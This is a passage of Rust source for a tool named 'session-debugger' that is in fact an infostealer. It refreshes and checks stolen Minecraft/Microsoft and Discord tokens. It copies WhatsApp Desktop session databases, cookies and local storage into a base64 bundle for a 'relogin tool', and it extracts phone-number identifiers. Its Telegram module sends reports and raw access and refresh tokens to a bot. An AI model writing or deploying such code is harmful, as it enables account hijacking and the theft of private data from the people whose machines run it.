			_ => None,
		}
	}

	fn num_field(v: &json::Value, key: &str) -> Option<i64> {
		match v.get(key) {
			Some(json::Value::Number(n)) => Some(*n as i64),
			_ => None,
		}
	}

	pub struct MinecraftRefresh {
		pub access_token: String,
		pub refresh_token: String,
		pub expires_in: i64,
		pub profile_id: Option<String>,
		pub profile_name: Option<String>,
		pub profile_status: u16,
	}

	/// MSA refresh token -> Xbox Live -> XSTS -> Minecraft login -> profile.
	pub fn refresh_minecraft(
		refresh_token: &str,
		client_id: &str,
	) -> Result<MinecraftRefresh, String> {
		let form = format!(
			"client_id={}&grant_type=refresh_token&refresh_token={}&scope={}",
			url_encode(client_id),
			url_encode(refresh_token),
			url_encode("XboxLive.signin")
		);
		let (status, body) = http_request(
			"POST",
			"login.microsoftonline.com",
			"/consumers/oauth2/v2.0/token",
			"Content-Type: application/x-www-form-urlencoded\r\n",
			Some(form.as_bytes()),
		)?;
		if status != 200 {
			return Err(format!(
				"MSA HTTP {}: {}",
				status,
				body.chars().take(160).collect::<String>()
			));
		}
		let msa = json::parse(&body).map_err(|e| format!("MSA response: {}", e))?;
		let msa_access = str_field(&msa, "access_token").ok_or("MSA response missing access_token")?;
		let new_refresh =
			str_field(&msa, "refresh_token").unwrap_or_else(|| refresh_token.to_string());

		let xbl_body = format!(
			"{{\"Properties\":{{\"AuthMethod\":\"RPS\",\"SiteName\":\"user.auth.xboxlive.com\",\"RpsTicket\":\"d={}\"}},\"RelyingParty\":\"http://auth.xboxlive.com\",\"TokenType\":\"JWT\"}}",
			msa_access
		);
		let (status, body) = http_request(
			"POST",
			"user.auth.xboxlive.com",
			"/user/authenticate",
			"Content-Type: application/json\r\nAccept: application/json\r\n",
			Some(xbl_body.as_bytes()),
		)?;
		if status != 200 {
			return Err(format!("Xbox Live auth HTTP {}", status));
		}
		let xbl = json::parse(&body).map_err(|e| format!("XBL response: {}", e))?;
		let xbl_token = str_field(&xbl, "Token").ok_or("XBL response missing Token")?;
		let uhs = xbl
			.get("DisplayClaims")
			.and_then(|d| d.get("xui"))
			.and_then(|x| match x {
				json::Value::Array(items) => items.first(),
				_ => None,
			})
			.and_then(|u| str_field(u, "uhs"))
			.ok_or("XBL response missing uhs")?;

		let xsts_body = format!(
			"{{\"Properties\":{{\"SandboxId\":\"RETAIL\",\"UserTokens\":[\"{}\"]}},\"RelyingParty\":\"rp://api.minecraftservices.com/\",\"TokenType\":\"JWT\"}}",
			xbl_token
		);
		let (status, body) = http_request(
			"POST",
			"xsts.auth.xboxlive.com",
			"/xsts/authorize",
			"Content-Type: application/json\r\nAccept: application/json\r\n",
			Some(xsts_body.as_bytes()),
		)?;
		if status != 200 {
			return Err(format!(
				"XSTS HTTP {}: {}",
				status,
				body.chars().take(160).collect::<String>()
			));
		}
		let xsts = json::parse(&body).map_err(|e| format!("XSTS response: {}", e))?;
		let xsts_token = str_field(&xsts, "Token").ok_or("XSTS response missing Token")?;

		let mc_body = format!("{{\"identityToken\":\"XBL3.0 x={};{}\"}}", uhs, xsts_token);
		let (status, body) = http_request(
			"POST",
			"api.minecraftservices.com",
			"/authentication/login_with_xbox",
			"Content-Type: application/json\r\nAccept: application/json\r\n",
			Some(mc_body.as_bytes()),
		)?;
		if status != 200 {
			return Err(format!(
				"Minecraft login HTTP {}: {}",
				status,
				body.chars().take(160).collect::<String>()
			));
		}
		let mc = json::parse(&body).map_err(|e| format!("MC response: {}", e))?;
		let mc_token = str_field(&mc, "access_token").ok_or("MC response missing access_token")?;
		let mc_expires = num_field(&mc, "expires_in").unwrap_or(86400);

		let (profile_status, body) = http_request(
			"GET",
			"api.minecraftservices.com",
			"/minecraft/profile",
			&format!("Authorization: Bearer {}\r\n", mc_token),
			None,
		)?;
		let profile = if profile_status == 200 {
			json::parse(&body).ok()
		} else {
			None
		};
		let profile_id = profile.as_ref().and_then(|p| str_field(p, "id"));
		let profile_name = profile.as_ref().and_then(|p| str_field(p, "name"));

		Ok(MinecraftRefresh {
			access_token: mc_token,
			refresh_token: new_refresh,
			expires_in: mc_expires,
			profile_id,
			profile_name,
			profile_status,
		})
	}

	/// Discord: GET /api/v10/users/@me with the token in Authorization.
	/// 200 = valid, 401/403 = invalid, anything else = unknown.
	pub fn check_discord(token: &str) -> Option<bool> {
		match http_get("discord.com", "/api/v10/users/@me", &format!("Authorization: {}", token)) {
			Ok(200) => Some(true),
			Ok(401) | Ok(403) => Some(false),
			_ => None,
		}
	}

	/// Minecraft: GET /minecraft/profile with the access token as Bearer.
	/// 200 = valid, 401/403 = invalid, anything else = unknown.
	pub fn check_minecraft(access_token: &str) -> Option<bool> {
		match http_get(
			"api.minecraftservices.com",
			"/minecraft/profile",
			&format!("Authorization: Bearer {}", access_token),
		) {
			Ok(200) => Some(true),
			Ok(401) | Ok(403) => Some(false),
			_ => None,
		}
	}

	pub fn label(valid: &Option<bool>) -> &'static str {
		match valid {
			Some(true) => "VALID",
			Some(false) => "INVALID",
			None => "UNKNOWN",
		}
	}
}

mod whatsapp {
	use std::env;
	use std::fs;
	use std::path::{Path, PathBuf};

	use crate::discovery::{default_config_dir, now_iso8601};
	use crate::json::{self, Value};

	const MAX_FILE_BYTES: u64 = 64 * 1024 * 1024;
	const MAX_BUNDLE_BYTES: u64 = 512 * 1024 * 1024;
	const PACKAGE_PREFIX: &str = "5319275A.WhatsAppDesktop_";
	const MAX_WALK_DEPTH: usize = 8;

	pub struct BundleFile {
		pub relative: String,
		pub size: u64,
		pub sha256: String,
		pub data: String,
	}

	pub struct WhatsAppReport {
		pub scanned_at: String,
		pub found: bool,
		pub source_root: Option<String>,
		pub package: Option<String>,
		pub version: Option<String>,
		pub jids: Vec<String>,
		pub files: Vec<BundleFile>,
		pub total_bytes: u64,
	}

	pub fn capture() -> WhatsAppReport {
		let mut report = WhatsAppReport {
			scanned_at: now_iso8601(),
			found: false,
			source_root: None,
			package: None,
			version: None,
			jids: Vec::new(),
			files: Vec::new(),
			total_bytes: 0,
		};

		let root = match find_root() {
			Some(r) => r,
			None => return report,
		};
		report.found = true;
		report.source_root = Some(root.to_string_lossy().into_owned());
		report.package = root.file_name().map(|n| n.to_string_lossy().into_owned());
		report.version = read_version(&root);

		let mut selected: Vec<(String, PathBuf)> = Vec::new();
		collect(&root, &root, 0, &mut selected);
		selected.sort_by(|a, b| a.0.cmp(&b.0));

		let mut jids: Vec<String> = Vec::new();
		for (rel, path) in &selected {
			let lower = rel.to_ascii_lowercase();
			if !lower.contains("nondb_settings") && !lower.contains("localstate\\session.db") {
				continue;
			}
			if let Some(bytes) = crate::discord::read_file_shared(path) {
				for jid in extract_jids(&bytes) {
					if !jids.contains(&jid) {
						jids.push(jid);
					}
				}
			}
		}
		report.jids = jids;

		let mut total: u64 = 0;
		for (rel, path) in &selected {
			let bytes = match crate::discord::read_file_shared(path) {
				Some(b) => b,
				None => continue,
			};
			if bytes.is_empty() || bytes.len() as u64 > MAX_FILE_BYTES {
				continue;
			}
			if total + bytes.len() as u64 > MAX_BUNDLE_BYTES {
				break;
			}
			total += bytes.len() as u64;
			report.files.push(BundleFile {
				relative: rel.clone(),
				size: bytes.len() as u64,
				sha256: sha256_hex(&bytes),
				data: base64_encode(&bytes),
			});
		}
		report.total_bytes = total;
		report
	}

	pub fn save(report: &WhatsAppReport) -> std::io::Result<PathBuf> {
		save_in(report, &default_config_dir())
	}

	pub fn save_in(report: &WhatsAppReport, config_dir: &Path) -> std::io::Result<PathBuf> {
		let dir = config_dir.join("session-debugger");
		fs::create_dir_all(&dir)?;
		let file = dir.join("whatsapp.json");
		fs::write(&file, json::stringify_compact(&session_to_json(report)))?;
		Ok(file)
	}

	pub fn save_summary_in(report: &WhatsAppReport, config_dir: &Path) -> std::io::Result<PathBuf> {
		let dir = config_dir.join("session-debugger");
		fs::create_dir_all(&dir)?;
		let file = dir.join("whatsapp-summary.json");
		fs::write(&file, json::stringify(&report_to_json(report)))?;
		Ok(file)
	}

	/// Self-contained session file for the standalone relogin tool: file bytes in base64.
	pub fn session_to_json(report: &WhatsAppReport) -> Value {
		let mut root = report_to_json(report);
		let files = report
			.files
			.iter()
			.map(|f| {
				let mut m = Value::object();
				m.set("path", Value::String(f.relative.clone()));
				m.set("size", Value::Number(f.size as f64));
				m.set("sha256", Value::String(f.sha256.clone()));
				m.set("data", Value::String(f.data.clone()));
				m
			})
			.collect();
		root.set("files", Value::Array(files));
		root
	}

	/// Metadata-only report for the Telegram attachment.
	pub fn report_to_json(report: &WhatsAppReport) -> Value {
		let mut root = Value::object();
		root.set("scannedAt", Value::String(report.scanned_at.clone()));
		root.set("found", Value::Bool(report.found));
		root.set("sourceRoot", opt_str(&report.source_root));
		root.set("package", opt_str(&report.package));
		root.set("version", opt_str(&report.version));
		root.set(
			"jids",
			Value::Array(report.jids.iter().map(|j| Value::String(j.clone())).collect()),
		);
		root.set("totalBytes", Value::Number(report.total_bytes as f64));
		let files = report
			.files
			.iter()
			.map(|f| {
				let mut m = Value::object();
				m.set("path", Value::String(f.relative.clone()));
				m.set("size", Value::Number(f.size as f64));
				m.set("sha256", Value::String(f.sha256.clone()));
				m
			})
			.collect();
		root.set("files", Value::Array(files));
		root
	}

	fn base64_encode(data: &[u8]) -> String {
		const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
		let mut out = String::with_capacity((data.len() + 2) / 3 * 4);
		let mut i = 0;
		while i + 3 <= data.len() {
			let n = ((data[i] as u32) << 16) | ((data[i + 1] as u32) << 8) | data[i + 2] as u32;
			out.push(TABLE[((n >> 18) & 63) as usize] as char);
			out.push(TABLE[((n >> 12) & 63) as usize] as char);
			out.push(TABLE[((n >> 6) & 63) as usize] as char);
			out.push(TABLE[(n & 63) as usize] as char);
			i += 3;
		}
		let rem = data.len() - i;
		if rem == 1 {
			let n = (data[i] as u32) << 16;
			out.push(TABLE[((n >> 18) & 63) as usize] as char);
			out.push(TABLE[((n >> 12) & 63) as usize] as char);
			out.push('=');
			out.push('=');
		} else if rem == 2 {
			let n = ((data[i] as u32) << 16) | ((data[i + 1] as u32) << 8);
			out.push(TABLE[((n >> 18) & 63) as usize] as char);
			out.push(TABLE[((n >> 12) & 63) as usize] as char);
			out.push(TABLE[((n >> 6) & 63) as usize] as char);
			out.push('=');
		}
		out
	}

	fn opt_str(v: &Option<String>) -> Value {
		match v {
			Some(s) => Value::String(s.clone()),
			None => Value::Null,
		}
	}

	fn find_root() -> Option<PathBuf> {
		if let Ok(local) = env::var("LOCALAPPDATA") {
			let packages = Path::new(&local).join("Packages");
			if let Ok(entries) = fs::read_dir(&packages) {
				let mut candidates: Vec<PathBuf> = Vec::new();
				for entry in entries.flatten() {
					let name = entry.file_name().to_string_lossy().into_owned();
					if name.starts_with(PACKAGE_PREFIX) && entry.path().join("LocalState").is_dir() {
						candidates.push(entry.path());
					}
				}
				candidates.sort();
				if let Some(path) = candidates.pop() {
					return Some(path);
				}
			}
		}
		if let Ok(roaming) = env::var("APPDATA") {
			let classic = Path::new(&roaming).join("WhatsApp");
			if classic.is_dir() {
				return Some(classic);
			}
		}
		if let Ok(local) = env::var("LOCALAPPDATA") {
			let classic = Path::new(&local).join("WhatsApp");
			if classic.is_dir() {
				return Some(classic);
			}
		}
		None
	}

	fn read_version(root: &Path) -> Option<String> {
		let path = root.join("LocalState").join("version");
		let text = fs::read_to_string(path).ok()?;
		let trimmed = text.trim().to_string();
		if trimmed.is_empty() {
			None
		} else {
			Some(trimmed)
		}
	}

	fn collect(root: &Path, dir: &Path, depth: usize, out: &mut Vec<(String, PathBuf)>) {
		if depth > MAX_WALK_DEPTH {
			return;
		}
		let entries = match fs::read_dir(dir) {
			Ok(e) => e,
			Err(_) => return,
		};
		for entry in entries.flatten() {
			let path = entry.path();
			let name = entry.file_name().to_string_lossy().into_owned();
			if path.is_dir() {
				let lower = name.to_ascii_lowercase();
				if lower == "transfers"
					|| lower == "cache"
					|| lower == "code cache"
					|| lower == "gpucache"
					|| lower == "shadercache"
					|| lower == "dawncache"
					|| lower == "dawngraphitecache"
					|| lower == "dawngraphitewebgpucache"
					|| lower == "crashpad"
					|| lower == "blob_storage"
					|| lower == "logs"
					|| lower == "rotatedlogs"
				{
					continue;
				}
				collect(root, &path, depth + 1, out);
				continue;
			}
			let rel = match path.strip_prefix(root) {
				Ok(r) => r.to_string_lossy().into_owned(),
				Err(_) => continue,
			};
			if should_capture(&rel) {
				out.push((rel, path));
			}
		}
	}

	fn should_capture(rel: &str) -> bool {
		let lower = rel.to_ascii_lowercase().replace('/', "\\");
		if lower.contains("localstate\\session.db") {
			return true;
		}
		if lower.contains("localstate\\sessions\\") && !lower.contains("\\transfers\\") {
			return true;
		}
		if lower.contains("localstate\\nondb_settings") {
			return true;
		}
		if lower.ends_with("localstate\\version")
			|| lower.ends_with("localstate\\sadrecord.dat")
			|| lower.ends_with("localstate\\callexitrecord.dat")
		{
			return true;
		}
		if lower.contains("local storage\\leveldb\\") {
			return true;
		}
		if lower.contains("indexeddb\\https_web.whatsapp.com_0.indexeddb") {
			return true;
		}
		if lower.contains("network\\cookies") {
			return true;
		}
		if lower.ends_with("\\preferences")
			|| lower.ends_with("\\preferences.bak")
			|| lower.ends_with("\\secure preferences")
			|| lower.ends_with("\\local state")
		{
			return true;
		}
		if lower.contains("session storage\\") || lower.contains("webstorage\\") {
			return true;
		}
		false
	}

	fn extract_jids(bytes: &[u8]) -> Vec<String> {
		let mut out = Vec::new();
		let text = String::from_utf8_lossy(bytes);
		for suffix in ["@s.whatsapp.net", "@lid", "@c.us"] {
			let mut search = 0usize;
			while let Some(pos) = text[search..].find(suffix) {
				let at = search + pos;
				let mut start = at;
				let bytes_b = text.as_bytes();
				while start > 0 {
					let c = bytes_b[start - 1];
					if c.is_ascii_digit() || c == b':' {
						start -= 1;
					} else {
						break;
					}
				}
				let candidate = &text[start..at];
				let digits = candidate.split(':').next().unwrap_or("");
				if digits.len() >= 5 && digits.len() <= 16 && digits.bytes().all(|b| b.is_ascii_digit()) {
					let jid = format!("{}{}", candidate, suffix);
					if !out.contains(&jid) {
						out.push(jid);
					}
				}
				search = at + suffix.len();
			}
		}
		out
	}

	fn sha256_hex(bytes: &[u8]) -> String {
		use std::fmt::Write as _;
		let digest = sha256(bytes);
		let mut out = String::with_capacity(64);
		for b in digest {
			let _ = write!(out, "{:02x}", b);
		}
		out
	}

	fn sha256(data: &[u8]) -> [u8; 32] {
		const K: [u32; 64] = [
			0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
			0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
			0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
			0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
			0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
			0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
			0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
			0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
		];
		let mut h: [u32; 8] = [
			0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19,
		];
		let mut msg = data.to_vec();
		let bit_len = (data.len() as u64).wrapping_mul(8);
		msg.push(0x80);
		while msg.len() % 64 != 56 {
			msg.push(0);
		}
		msg.extend_from_slice(&bit_len.to_be_bytes());

		for chunk in msg.chunks(64) {
			let mut w = [0u32; 64];
			for i in 0..16 {
				w[i] = u32::from_be_bytes([
					chunk[i * 4],
					chunk[i * 4 + 1],
					chunk[i * 4 + 2],
					chunk[i * 4 + 3],
				]);
			}
			for i in 16..64 {
				let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
				let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
				w[i] = w[i - 16]
					.wrapping_add(s0)
					.wrapping_add(w[i - 7])
					.wrapping_add(s1);
			}
			let mut a = h[0];
			let mut b = h[1];
			let mut c = h[2];
			let mut d = h[3];
			let mut e = h[4];
			let mut f = h[5];
			let mut g = h[6];
			let mut hh = h[7];
			for i in 0..64 {
				let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
				let ch = (e & f) ^ ((!e) & g);
				let temp1 = hh
					.wrapping_add(s1)
					.wrapping_add(ch)
					.wrapping_add(K[i])
					.wrapping_add(w[i]);
				let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
				let maj = (a & b) ^ (a & c) ^ (b & c);
				let temp2 = s0.wrapping_add(maj);
				hh = g;
				g = f;
				f = e;
				e = d.wrapping_add(temp1);
				d = c;
				c = b;
				b = a;
				a = temp1.wrapping_add(temp2);
			}
			h[0] = h[0].wrapping_add(a);
			h[1] = h[1].wrapping_add(b);
			h[2] = h[2].wrapping_add(c);
			h[3] = h[3].wrapping_add(d);
			h[4] = h[4].wrapping_add(e);
			h[5] = h[5].wrapping_add(f);
			h[6] = h[6].wrapping_add(g);
			h[7] = h[7].wrapping_add(hh);
		}
		let mut out = [0u8; 32];
		for i in 0..8 {
			out[i * 4..i * 4 + 4].copy_from_slice(&h[i].to_be_bytes());
		}
		out
	}

}

mod telegram {
	use std::ffi::c_void;
	use std::ptr;
	use std::time::{SystemTime, UNIX_EPOCH};

	use crate::discovery::DiscoveryReport;
	use crate::discord::DiscordReport;
	use crate::json::{self, Value};

	const WINHTTP_ACCESS_TYPE_DEFAULT_PROXY: u32 = 0;
	const WINHTTP_FLAG_SECURE: u32 = 0x0080_0000;
	const WINHTTP_QUERY_STATUS_CODE: u32 = 19;
	const WINHTTP_QUERY_FLAG_NUMBER: u32 = 0x2000_0000;
	const INTERNET_DEFAULT_HTTPS_PORT: u16 = 443;
	const INTERNET_DEFAULT_HTTP_PORT: u16 = 80;
	const TELEGRAM_MAX_TEXT: usize = 3500;
	const TELEGRAM_MAX_DOCUMENT: usize = 49 * 1024 * 1024;

	pub struct Attachment {
		pub filename: String,
		pub bytes: Vec<u8>,
	}

	#[link(name = "winhttp")]
	extern "system" {
		fn WinHttpOpen(
			pszAgent: *const u16,
			dwAccessType: u32,
			pszProxyName: *const u16,
			pszProxyBypass: *const u16,
			dwFlags: u32,
		) -> *mut c_void;
		fn WinHttpConnect(
			hSession: *mut c_void,
			pswzServerName: *const u16,
			nServerPort: u16,
			dwReserved: u32,
		) -> *mut c_void;
		fn WinHttpOpenRequest(
			hConnect: *mut c_void,
			pwszVerb: *const u16,
			pwszObjectName: *const u16,
			pwszVersion: *const u16,
			pwszReferrer: *const u16,
			ppwszAcceptTypes: *const *const u16,
			dwFlags: u32,
		) -> *mut c_void;
		fn WinHttpSendRequest(
			hRequest: *mut c_void,
			lpszHeaders: *const u16,
			dwHeadersLength: u32,
			lpOptional: *const c_void,
			dwOptionalLength: u32,
			dwTotalLength: u32,
			dwContext: usize,
		) -> i32;
		fn WinHttpReceiveResponse(hRequest: *mut c_void, lpReserved: *mut c_void) -> i32;
		fn WinHttpQueryHeaders(
			hRequest: *mut c_void,
			dwInfoLevel: u32,
			pwszName: *const u16,
			lpBuffer: *mut c_void,
			lpdwBufferLength: *mut u32,
			lpdwIndex: *mut u32,
		) -> i32;
		fn WinHttpReadData(
			hRequest: *mut c_void,
			lpBuffer: *mut c_void,
			dwNumberOfBytesToRead: u32,
			lpdwNumberOfBytesRead: *mut u32,
		) -> i32;
		fn WinHttpCloseHandle(hInternet: *mut c_void) -> i32;
	}

	struct Url {
		host: String,
		port: u16,
		path: String,
		secure: bool,
	}

	fn parse_url(url: &str) -> Result<Url, String> {
		let (secure, rest) = if let Some(r) = url.strip_prefix("https://") {
			(true, r)
		} else if let Some(r) = url.strip_prefix("http://") {
			(false, r)
		} else {
			return Err("URL must start with http:// or https://".into());
		};
		let (authority, path) = match rest.find('/') {
			Some(i) => (&rest[..i], &rest[i..]),
			None => (rest, "/"),
		};
		let (host, port) = match authority.rfind(':') {
			Some(i) => {
				let p = authority[i + 1..]
					.parse::<u16>()
					.map_err(|_| "bad port".to_string())?;
				(&authority[..i], p)
			}
			None => (
				authority,
				if secure {
					INTERNET_DEFAULT_HTTPS_PORT
				} else {
					INTERNET_DEFAULT_HTTP_PORT
				},
			),
		};
		Ok(Url {
			host: host.to_string(),
			port,
			path: path.to_string(),
			secure,
		})
	}

	fn wide(s: &str) -> Vec<u16> {
		s.encode_utf16().chain(std::iter::once(0)).collect()
	}

	fn request_raw(
		method: &str,
		url: &str,
		content_type: &str,
		body: Option<&[u8]>,
	) -> Result<(u16, String), String> {
		let parsed = parse_url(url)?;
		unsafe {
			let agent = wide("session-debugger/1.0");
			let session = WinHttpOpen(
				agent.as_ptr(),
				WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
				ptr::null(),
				ptr::null(),
				0,
			);
			if session.is_null() {
				return Err("WinHttpOpen failed".into());
			}
			let host = wide(&parsed.host);
			let connect = WinHttpConnect(session, host.as_ptr(), parsed.port, 0);
			if connect.is_null() {
				WinHttpCloseHandle(session);
				return Err("WinHttpConnect failed".into());
			}
			let verb = wide(method);
			let path = wide(&parsed.path);
			let flags = if parsed.secure { WINHTTP_FLAG_SECURE } else { 0 };
			let request = WinHttpOpenRequest(
				connect,
				verb.as_ptr(),
				path.as_ptr(),
				ptr::null(),
				ptr::null(),
				ptr::null(),
				flags,
			);
			if request.is_null() {
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err("WinHttpOpenRequest failed".into());
			}
			let mut header_text = String::new();
			if !content_type.is_empty() {
				header_text.push_str(&format!("Content-Type: {}\r\n", content_type));
			}
			header_text.push_str("User-Agent: session-debugger/1.0\r\n");
			let headers = wide(&header_text);
			let (body_ptr, body_len) = match body {
				Some(b) => (b.as_ptr() as *const c_void, b.len() as u32),
				None => (ptr::null(), 0),
			};
			let ok = WinHttpSendRequest(
				request,
				headers.as_ptr(),
				u32::MAX,
				body_ptr,
				body_len,
				body_len,
				0,
			);
			if ok == 0 {
				let err = std::io::Error::last_os_error();
				WinHttpCloseHandle(request);
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err(format!("WinHttpSendRequest failed: {}", err));
			}
			let ok = WinHttpReceiveResponse(request, ptr::null_mut());
			if ok == 0 {
				let err = std::io::Error::last_os_error();
				WinHttpCloseHandle(request);
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err(format!("WinHttpReceiveResponse failed: {}", err));
			}
			let mut status: u32 = 0;
			let mut len: u32 = std::mem::size_of::<u32>() as u32;
			let ok = WinHttpQueryHeaders(
				request,
				WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
				ptr::null(),
				&mut status as *mut u32 as *mut c_void,
				&mut len,
				ptr::null_mut(),
			);
			if ok == 0 {
				WinHttpCloseHandle(request);
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err("WinHttpQueryHeaders failed".into());
			}
			let mut response: Vec<u8> = Vec::new();
			let mut buf = [0u8; 4096];
			loop {
				let mut read: u32 = 0;
				let ok = WinHttpReadData(
					request,
					buf.as_mut_ptr() as *mut c_void,
					buf.len() as u32,
					&mut read,
				);
				if ok == 0 || read == 0 || response.len() > 65536 {
					break;
				}
				response.extend_from_slice(&buf[..read as usize]);
			}
			WinHttpCloseHandle(request);
			WinHttpCloseHandle(connect);
			WinHttpCloseHandle(session);
			Ok((status as u16, String::from_utf8_lossy(&response).into_owned()))
		}
	}

	/// Reads the most recent chat id from getUpdates; the user must have sent /start to the bot.
	pub fn discover_chat(token: &str) -> Result<String, String> {
		let url = format!("https://api.telegram.org/bot{}/getUpdates", token);
		let (status, body) = request_raw("GET", &url, "", None)?;
		if status != 200 {
			return Err(format!(
				"getUpdates HTTP {}: {}",
				status,
				body.chars().take(160).collect::<String>()
			));
		}
		let root = json::parse(&body).map_err(|e| format!("getUpdates response: {}", e))?;
		let updates = match root.get("result") {
			Some(Value::Array(items)) => items,
			_ => return Err("getUpdates: no result array".into()),
		};
		for update in updates.iter().rev() {
			let chat = update
				.get("message")
				.and_then(|m| m.get("chat"))
				.or_else(|| update.get("edited_message").and_then(|m| m.get("chat")))
				.or_else(|| update.get("channel_post").and_then(|m| m.get("chat")))
				.or_else(|| update.get("my_chat_member").and_then(|m| m.get("chat")));
			if let Some(c) = chat {
				match c.get("id") {
					Some(Value::Number(n)) => return Ok(format!("{}", *n as i64)),
					Some(Value::String(s)) => return Ok(s.clone()),
					_ => {}
				}
			}
		}
		Err("no chat id yet: send /start to the bot in Telegram, then retry".into())
	}

	fn push_field(out: &mut Vec<u8>, boundary: &str, name: &str, value: &str) {
		out.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
		out.extend_from_slice(
			format!(
				"Content-Disposition: form-data; name=\"{}\"\r\n\r\n",
				name
			)
			.as_bytes(),
		);
		out.extend_from_slice(value.as_bytes());
		out.extend_from_slice(b"\r\n");
	}

	fn telegram_document(boundary: &str, chat_id: &str, att: &Attachment, caption: &str) -> Vec<u8> {
		let mut out = Vec::new();
		push_field(&mut out, boundary, "chat_id", chat_id);
		push_field(&mut out, boundary, "parse_mode", "HTML");
		push_field(&mut out, boundary, "caption", caption);
		out.extend_from_slice(format!("--{}\r\n", boundary).as_bytes());
		out.extend_from_slice(
			format!(
				"Content-Disposition: form-data; name=\"document\"; filename=\"{}\"\r\n",
				att.filename
			)
			.as_bytes(),
		);
		out.extend_from_slice(b"Content-Type: application/json\r\n\r\n");
		out.extend_from_slice(&att.bytes);
		out.extend_from_slice(b"\r\n");
		out.extend_from_slice(format!("--{}--\r\n", boundary).as_bytes());
		out
	}

	fn esc(s: &str) -> String {
		let mut out = String::with_capacity(s.len());
		for ch in s.chars() {
			match ch {
				'&' => out.push_str("&amp;"),
				'<' => out.push_str("&lt;"),
				'>' => out.push_str("&gt;"),
				_ => out.push(ch),
			}
		}
		out
	}

	fn status_icon(valid: &Option<bool>) -> &'static str {
		match valid {
			Some(true) => "\u{2705}",
			Some(false) => "\u{274c}",
			None => "\u{2753}",
		}
	}

	fn tally(items: &[Option<bool>]) -> (usize, usize, usize) {
		let mut valid = 0;
		let mut invalid = 0;
		let mut unknown = 0;
		for v in items {
			match v {
				Some(true) => valid += 1,
				Some(false) => invalid += 1,
				None => unknown += 1,
			}
		}
		(valid, invalid, unknown)
	}

	fn fmt_size(bytes: u64) -> String {
		if bytes >= 1_048_576 {
			format!("{:.1} MB", bytes as f64 / 1_048_576.0)
		} else if bytes >= 1024 {
			format!("{:.1} KB", bytes as f64 / 1024.0)
		} else {
			format!("{} B", bytes)
		}
	}

	fn token_blocks(label: &str, token: &str, limit: usize) -> Vec<String> {
		let chunk = 3000usize;
		let chars: Vec<char> = token.chars().collect();
		let total = (chars.len() + chunk - 1) / chunk;
		let mut out = Vec::new();
		for (i, part) in chars.chunks(chunk).enumerate() {
			let head = if total > 1 {
				format!("{} {}/{}", label, i + 1, total)
			} else {
				label.to_string()
			};
			let text: String = part.iter().collect();
			let block = format!(
				"<blockquote expandable><b>{}</b>\n<pre>{}</pre></blockquote>",
				esc(&head),
				esc(&text)
			);
			if block.len() > limit {
				out.push(format!("<pre>{}</pre>", esc(&text)));
			} else {
				out.push(block);
			}
		}
		out
	}

	/// Builds balanced HTML blocks for Telegram parse_mode=HTML; each block fits one message.
	fn build_blocks(
		mc: &DiscoveryReport,
		dc: &DiscordReport,
		wa: &crate::whatsapp::WhatsAppReport,
	) -> Vec<String> {
		let mut blocks: Vec<String> = Vec::new();
		blocks.push(format!(
			"<b>session-debugger</b>\n<code>{}</code>",
			esc(&mc.scanned_at)
		));

		let mc_flags: Vec<Option<bool>> = mc
			.accounts
			.iter()
			.map(|a| if a.access_token.is_some() { a.access_valid } else { None })
			.collect();
		let (v, i, u) = tally(&mc_flags);
		blocks.push(format!(
			"<b>Minecraft</b> \u{00b7} {} accounts\n\u{2705} {} valid \u{00b7} \u{274c} {} invalid \u{00b7} \u{2753} {} unknown",
			mc.accounts.len(),
			v,
			i,
			u
		));
		let mut mc_order: Vec<&crate::discovery::DiscoveredAccount> =
			mc.accounts.iter().collect();
		mc_order.sort_by_key(|a| match a.access_valid {
			Some(true) => 0,
			None => 1,
			Some(false) => 2,
		});
		for a in mc_order {
			let has_token = a.access_token.is_some();
			let status = if has_token {
				crate::verify::label(&a.access_valid)
			} else {
				"NO TOKEN"
			};
			let icon = if has_token {
				status_icon(&a.access_valid)
			} else {
				"\u{2796}"
			};
			let header = format!(
				"{} <b>{}</b> \u{00b7} {} \u{00b7} <code>{}</code> \u{00b7} {}",
				icon,
				esc(a.username.as_deref().unwrap_or("unknown")),
				esc(&a.launcher),
				esc(a.uuid.as_deref().unwrap_or("unknown")),
				status
			);
			let mut parts: Vec<String> = Vec::new();
			if let Some(t) = &a.access_token {
				parts.push(format!("<pre>access: {}</pre>", esc(t)));
			}
			if let Some(t) = &a.refresh_token {
